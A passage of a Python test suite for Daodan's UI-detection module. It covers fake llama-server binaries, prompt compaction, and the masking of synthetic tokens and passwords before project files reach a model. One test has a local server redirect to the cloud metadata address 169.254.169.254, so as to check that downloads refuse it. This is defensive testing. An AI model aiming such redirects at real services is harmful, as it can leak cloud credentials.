    assert (out_tar / "llama-b12924" / "libllama.so").read_bytes() == lib_bytes


def test_managed_llama_server_lifecycle_and_cli(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("DAODAN_MUKADE", str(_make_fake_mukade_proxy(tmp_path / "mukade-bin")))
    fake_server_code = """
import json
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer

args = sys.argv[1:]
port = int(args[args.index("--port") + 1])
host = args[args.index("--host") + 1]

class Handler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        return
    def do_GET(self):
        if self.path == "/health":
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b'{"status":"ok"}')
            return
        self.send_response(404)
        self.end_headers()
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        self.rfile.read(length)
        payload = {
            "choices": [{
                "message": {
                    "content": json.dumps({
                        "targets": [{
                            "name": "Managed Web",
                            "technology": "react",
                            "kind": "app",
                            "surface": "web",
                            "root": ".",
                            "command": {"argv": ["npm", "run", "dev"], "cwd": ".", "port": 5173},
                        }],
                        "gaps": [],
                    })
                }
            }]
        }
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(json.dumps(payload).encode("utf-8"))

HTTPServer((host, port), Handler).serve_forever()
"""
    binary = _make_fake_llama_bin(tmp_path / "bin", "llama-server", fake_server_code)
    gguf = tmp_path / "daodan-ui.gguf"
    gguf.write_bytes(b"GGUF-stub-weights")
    packet = ui.ContextPacket(
        stack=(ui.StackEntry("react"),),
        modules=(ui.ModuleNode(name="web", root=".", tool="npm"),),
        files=(ui.FileSnippet("package.json", '{"scripts":{"dev":"vite"}}'),),
    )

    with ui.ManagedLlamaServer(binary, gguf, work_dir=tmp_path / "run", start_timeout=10.0, mask=mask_prompt) as client:
        assert client.endpoint.startswith("http://127.0.0.1:")
        detected = ui.detect(packet, model=client)
        assert detected.state == "ran"
        assert len(detected.targets) == 1
        assert detected.targets[0].name == "Managed Web"
        assert detected.targets[0].command == ui.StartCommand(argv=("npm", "run", "dev"), cwd=".", port=5173)

    # CLI --llama-bin + --gguf runs ManagedLlamaServer and tears it down cleanly.
    pkt_file = tmp_path / "packet.json"
    pkt_file.write_text(json.dumps(packet.to_dict()), encoding="utf-8")
    out = io.StringIO()
    assert ui.main(
        ["detect", str(pkt_file), "--llama-bin", str(binary), "--gguf", str(gguf)], stdout=out, mask=mask_prompt
    ) == 0
    assert json.loads(out.getvalue())["targets"][0]["name"] == "Managed Web"

    # Passing only --gguf without --llama-bin fails clearly with exit code 2.
    err = io.StringIO()
    assert ui.main(["detect", str(pkt_file), "--gguf", str(gguf)], stderr=err) == 2
    assert "--llama-bin and --gguf" in err.getvalue()

    # Early-crashing binary raises RuntimeError with exit code and log tail.
    crashing = _make_fake_llama_bin(
        tmp_path / "bad-bin",
        "llama-server",
        "import sys; sys.stderr.write('bad-gguf-header\\n'); sys.exit(7)\n",
    )
    server = ui.ManagedLlamaServer(crashing, gguf, work_dir=tmp_path / "run-bad", start_timeout=5.0)
    with pytest.raises(RuntimeError, match="exited early with code 7.*bad-gguf-header"):
        server.start()
    assert not server.is_running()


def test_compact_prompt_and_remote_model_schema_alignment():
    big_content = "x" * 3_500
    many_files = tuple(
        ui.FileSnippet(path=f"pkg{i}/README.md", content=f"cmd_{i} " + ("y" * 2_300))
        for i in range(12)
    )
    packet = ui.ContextPacket(
        stack=ui.normalize_stack(["nextjs", "storybook"]),
        modules=(
            ui.ModuleNode(name="web", root="apps/web", tool="pnpm", manifest="apps/web/package.json",
                          technologies=("nextjs",), libraries=("react",)),
        ),
        edges=(ui.ModuleEdge(source="web", target="ui", kind="workspace dependency"),),
        paths=("apps/web/package.json",),
        files=(ui.FileSnippet(path="README.md", content=big_content), *many_files),
    )

    rendered = ui.compact_prompt(packet)
    assert len(rendered) <= ui.PROMPT_MAX_CHARS
    assert rendered.endswith("[truncated]")
    assert "STACK: nextjs | storybook" in rendered
    assert "MODULES:\n- web @apps/web tool=pnpm manifest=apps/web/package.json tech=nextjs lib=react" in rendered
    assert "EDGES:\n- web -> ui (workspace dependency)" in rendered
    assert "PATHS: apps/web/package.json" in rendered
    assert ("x" * 2_401) not in rendered

    assert ui.prompt_command_grounded(["pnpm", "run", "dev"], "FILES:\n=== pkg ===\npnpm dev") is True
    assert ui.prompt_command_grounded(["mvn", "spring-boot:run"], "FILES:\n=== pom.xml ===\nspring-boot") is False

    model = ui.RemoteModel(endpoint="http://127.0.0.1:8080", mask=mask_prompt)
    payload = model.build_payload(packet.stack, context=packet, ui_kinds=ui.UI_KINDS, surfaces=ui.SURFACES)
    assert payload["messages"][1]["content"] == rendered
    schema = payload["response_format"]["json_schema"]["schema"]
    assert schema["required"] == ["targets", "gaps"]
    target_schema = schema["properties"]["targets"]["items"]
    assert target_schema["required"] == ["name", "technology", "kind", "surface", "root", "command"]
    assert target_schema["properties"]["name"] == {"type": "string", "minLength": 1}
    assert "remedy" not in schema["properties"]["gaps"]["items"]["properties"]


def test_the_ui_model_reads_the_project_s_text_only_through_the_secret_check(tmp_path, monkeypatch):
    """The packet carries the project's own manifests and configuration. `daodan ui detect` sends it through Daodan's
    secret check before a model reads it; `daodan.ui` alone has no check, and then sends nothing (a stand-in Mukade
    records what a model would read)."""
    from secret_formats import BY_NAME

    from daodan import __main__ as daodan_command
    from daodan.ui import remote_model

    token = BY_NAME["github-classic-pat"].value("ui-detect")
    sent = tmp_path / "sent.txt"
    answer = json.dumps({"schema": "mukade.ask/1", "ok": True, "text": json.dumps({"targets": [], "gaps": []})})
    script = (f"import pathlib, sys\npathlib.Path({str(sent)!r}).write_text(sys.stdin.read(), encoding='utf-8')\n"
              f"print({answer!r})\n")
    monkeypatch.setenv("DAODAN_MUKADE", str(_make_fake_llama_bin(tmp_path / "mukade-bin", "mukade", script)))
    compose = f"services:\n  web:\n    environment:\n      GITHUB_TOKEN: {token}\n"
    packet = ui.ContextPacket(stack=ui.normalize_stack(["vite"]), files=(ui.FileSnippet("compose.yaml", compose),))
    pkt_file = tmp_path / "packet.json"
    pkt_file.write_text(json.dumps(packet.to_dict()), encoding="utf-8")
    words = ["detect", str(pkt_file), "--model-url", "http://127.0.0.1:9"]

    with pytest.raises(SystemExit) as ended:
        daodan_command.main(["ui", *words])
    assert ended.value.code == 0
    prompt = sent.read_text(encoding="utf-8")
    assert token not in prompt
    assert "GITHUB_TOKEN: " + "*" * 10 in prompt and "services:" in prompt
    sent.unlink()

    def unreadable(text: str, _name: str | None = None) -> str:
        raise ValueError(f"could not check {text}")

    for mask, detail in ((None, remote_model.NO_SECRET_CHECK), (unreadable, remote_model.SECRET_CHECK_FAILED)):
        out = io.StringIO()
        assert ui.main(words, stdout=out, mask=mask) == 0
        result = json.loads(out.getvalue())
        assert not sent.exists() and token not in out.getvalue()
        assert result["state"] == "stub" and result["targets"] == []
        assert [(gap["kind"], gap["detail"]) for gap in result["gaps"]] == [(ui.MODEL_ERROR_GAP_KIND, detail)]
    with pytest.raises(ValueError, match="no secret check"):
        ui.RemoteModel(endpoint="http://127.0.0.1:9").build_payload(
            packet.stack, context=packet, ui_kinds=ui.UI_KINDS, surfaces=ui.SURFACES
        )


NAMED_SETTINGS = ((".env", "DB_PASSWORD={value}\n"),
                  ("compose.yaml", "services:\n  db:\n    environment:\n      POSTGRES_PASSWORD: {value}\n"))


@pytest.mark.parametrize(("name", "template"), NAMED_SETTINGS, ids=[name for name, _ in NAMED_SETTINGS])
def test_a_named_setting_reaches_the_ui_model_masked_under_its_own_path(tmp_path, monkeypatch, name, template):
    """A named setting is read by a rule scoped to a path, so each file of the packet is checked under its own path
    before the prompt is checked whole: through `daodan ui detect` (a stand-in Mukade records what a model would read)
    and through the pipeline's engine adapter (a stand-in engine records its task)."""
    from secret_formats import ALNUM, Draw

    from daodan import __main__ as daodan_command
    from daodan.core import secret_mask, ui_context

    value = Draw(f"ui-named/{name}").chars(ALNUM, 24)
    text = template.format(value=value)
    assert value not in secret_mask.masked(text, name)["text"]  # the rule that reads it under its own name
    packet = ui.ContextPacket(stack=ui.normalize_stack(["vite"]), files=(ui.FileSnippet(name, text),))

    sent = tmp_path / "sent.txt"
    answer = json.dumps({"schema": "mukade.ask/1", "ok": True, "text": json.dumps({"targets": [], "gaps": []})})
    script = (f"import pathlib, sys\npathlib.Path({str(sent)!r}).write_text(sys.stdin.read(), encoding='utf-8')\n"
              f"print({answer!r})\n")
    monkeypatch.setenv("DAODAN_MUKADE", str(_make_fake_llama_bin(tmp_path / "mukade-bin", "mukade", script)))
    pkt_file = tmp_path / "packet.json"
    pkt_file.write_text(json.dumps(packet.to_dict()), encoding="utf-8")
    with pytest.raises(SystemExit) as ended:
        daodan_command.main(["ui", "detect", str(pkt_file), "--model-url", "http://127.0.0.1:9"])
    assert ended.value.code == 0
    prompt = sent.read_text(encoding="utf-8")
    assert value not in prompt and f"=== {name} ===" in prompt

    class Engine:
        DECODES = True
        tasks: list[dict] = []

        def run(self, task, *_):
            self.tasks.append(task)
            return {"state": "done", "text": json.dumps({"targets": [], "gaps": []})}

    engine = Engine()
    assert ui_context._EngineUIModel(engine)(packet.stack, context=packet) == ((), ())
    assert len(engine.tasks) == 1 and value not in engine.tasks[0]["prompt"]
    assert f"=== {name} ===" in engine.tasks[0]["prompt"]

    def unreadable(text, path=None):
        raise RuntimeError(f"could not check {path}: {text}")

    monkeypatch.setattr(secret_mask, "masked", unreadable)  # the check fails: the adapter sends nothing
    targets, gaps = ui_context._EngineUIModel(engine)(packet.stack, context=packet)
    assert targets == () and [gap.kind for gap in gaps] == [ui.MODEL_ERROR_GAP_KIND] and len(engine.tasks) == 1
    assert value not in json.dumps([gap.detail for gap in gaps])


def test_remote_model_repr_hides_api_key_and_validate_handles_truncated_paths_and_drive_prefix():
    model = ui.RemoteModel(endpoint="http://127.0.0.1:9", api_key="super-secret-api-key")
    assert "super-secret-api-key" not in repr(model)

    paths = tuple(f"pkg/file_{i}.py" for i in range(ui.MAX_PATHS_PER_CASE))
    packet = ui.ContextPacket(stack=ui.normalize_stack(["python"]), paths=paths)
    cmd = ui.StartCommand(argv=("python", "other/app.py"), cwd=".", source="model")
    assert ui.validate_command(cmd, context=packet) is None

    drive_cmd = ui.StartCommand(argv=("python", "C:secret.py"), cwd=".", source="model")
    assert ui.validate_command(drive_cmd, context=packet) is not None


def test_download_verified_rejects_redirect_to_non_https_target(tmp_path: Path) -> None:
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    import threading

    class RedirectHandler(BaseHTTPRequestHandler):
        def log_message(self, format, *args):  # noqa: A002
            return

        def do_GET(self):
            self.send_response(302)
            self.send_header("Location", "http://169.254.169.254/latest/meta-data")
            self.end_headers()

    srv = ThreadingHTTPServer(("127.0.0.1", 0), RedirectHandler)
    port = srv.server_address[1]
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    try:
        with pytest.raises(ValueError, match="https"):
            ui.download_verified(f"http://127.0.0.1:{port}/redirect", tmp_path / "out.bin", sha256="0" * 64)
    finally:
        srv.shutdown()
        srv.server_close()
